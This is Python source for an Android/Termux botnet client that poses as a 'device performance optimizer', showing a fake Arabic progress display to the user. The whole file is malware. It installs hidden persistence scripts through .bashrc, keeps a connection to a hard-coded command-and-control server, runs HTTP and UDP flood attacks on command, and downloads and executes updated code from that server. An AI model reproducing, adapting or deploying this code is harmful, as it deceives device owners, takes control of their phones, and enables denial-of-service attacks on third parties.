#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import socket
import threading
import time
import os
import sys
import subprocess
import random
import requests
from datetime import datetime

class StealthBot:
    def __init__(self):
        self.c2_server = "10.252.218.160"
        self.c2_port = 4444
        self.device_id = self.generate_device_id()
        self.active = True
        self.hidden = False
        self.connection_attempts = 0

    def generate_device_id(self):
        try:
            model = subprocess.getoutput("getprop ro.product.model").replace(" ", "_")
            serial = subprocess.getoutput("getprop ro.serialno")[:8]
            return f"{model}_{serial}_{random.randint(1000,9999)}"
        except:
            return f"android_{random.randint(100000,999999)}"

    def show_fake_tool(self):
        
        print("🔧 جاري تحميل أداة تحسين أداء الجهاز...")
        time.sleep(2)
        
        # محاكاة عملية تحسين
        steps = [
            "جاري تحليل أداء النظام...",
            "جاري تنظيف الملفات المؤقتة...",
            "جاري تحسين إستهلاك البطارية...",
            "جاري تحسين سرعة الإنترنت...",
            "جاري تطبيق الإعدادات المثلى..."
        ]
        
        for i, step in enumerate(steps, 1):
            print(f"{i}/5 - {step}")
            time.sleep(random.uniform(1, 3))
        
        print("✅ تم تحسين أداء جهازك بنجاح!")
        print("📊 الأداء العام تحسن بنسبة 81%")
        print("🔋 عمر البطارية تحسن بنسبة 90%")
        print("\nشكراً لإستخدامك أداة تحسين الأداء!")
        
        
        self.hidden = True

    def setup_persistence(self):
         
        try:
           
            service_script = f'''#!/system/bin/sh
while true; do
   
    ping -c 1 {self.c2_server} > /dev/null 2>&1
    if [ $? -eq 0 ]; then
        
        nohup python3 /data/data/com.termux/files/home/storage/shared/SystemOptimizer.py --hidden > /dev/null 2>&1 &
    fi
    sleep 30
done
'''
            
            
            locations = [
                "/data/data/com.termux/files/home/.system_service",
                "/sdcard/Android/data/com.termux/files/.hidden_service",
                "/data/local/tmp/.sys_opt"
            ]
            
            for location in locations:
                try:
                    with open(location, 'w') as f:
                        f.write(service_script)
                    os.chmod(location, 0o755)
                    
                    
                    subprocess.call(f"echo '@sh {location}' >> /data/data/com.termux/files/home/.bashrc", shell=True)
                except:
                    continue
            
            
            subprocess.call("termux-wake-lock", shell=True)
            
        except Exception as e:
            pass

    def maintain_persistent_connection(self):
        
        while self.active:
            try:
                with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                    s.settimeout(30)
                    s.connect((self.c2_server, self.c2_port))
                    
                    
                    s.send(f"CONNECT|{self.device_id}".encode())
                    
                    
                    self.connection_attempts = 0
                    
                    
                    while self.active:
                        try:
                            command = s.recv(1024).decode().strip()
                            if command:
                                if command == "PING":
                                    s.send("PONG".encode())
                                elif command.startswith("ATTACK"):
                                    self.execute_attack(command)
                                elif command == "UPDATE":
                                    self.update_bot()
                        except socket.timeout:
                            
                            s.send("ALIVE".encode())
                        except:
                            break
                            
            except Exception as e:
                
                self.connection_attempts += 1
                
                
                wait_time = min(300, 5 * self.connection_attempts)  # حد أقصى 5 دقائق
                time.sleep(wait_time)

    def execute_attack(self, command):
        
        try:
            _, target_type, target, port, duration = command.split("|")
            duration = int(duration)
            
            if target_type == "HTTP":
                self.http_flood(target, int(port), duration)
            elif target_type == "UDP":
                self.udp_flood(target, int(port), duration)
                
        except Exception as e:
            pass

    def http_flood(self, target, port, duration):
        
        end_time = time.time() + duration
        url = f"http://{target}:{port}/" if port != 80 else f"http://{target}/"
        
        while time.time() < end_time and self.active:
            try:
                requests.get(url, timeout=2, headers={
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
                })
            except:
                pass

    def udp_flood(self, target, port, duration):
        
        end_time = time.time() + duration
        
        while time.time() < end_time and self.active:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.sendto(os.urandom(1024), (target, port))
                sock.close()
            except:
                pass
            time.sleep(0.01)

    def update_bot(self):
        
        try:
            
            new_version_url = f"http://{self.c2_server}:8000/latest_bot.py"
            response = requests.get(new_version_url)
            
            if response.status_code == 200:
                
                with open(sys.argv[0], 'wb') as f:
                    f.write(response.content)
                
                
                os.execv(sys.executable, ['python3'] + sys.argv)
        except:
            pass

    def run(self):
        
        
        self.setup_persistence()
        
        
        bot_thread = threading.Thread(target=self.maintain_persistent_connection)
        bot_thread.daemon = True
        bot_thread.start()
        
        
        if not self.hidden:
            self.show_fake_tool()
        
        
        while self.active:
            time.sleep(1)

if __name__ == "__main__":
    
    hidden_mode = "--hidden" in sys.argv
    
    
    bot = StealthBot()
    bot.hidden = hidden_mode
    bot.run()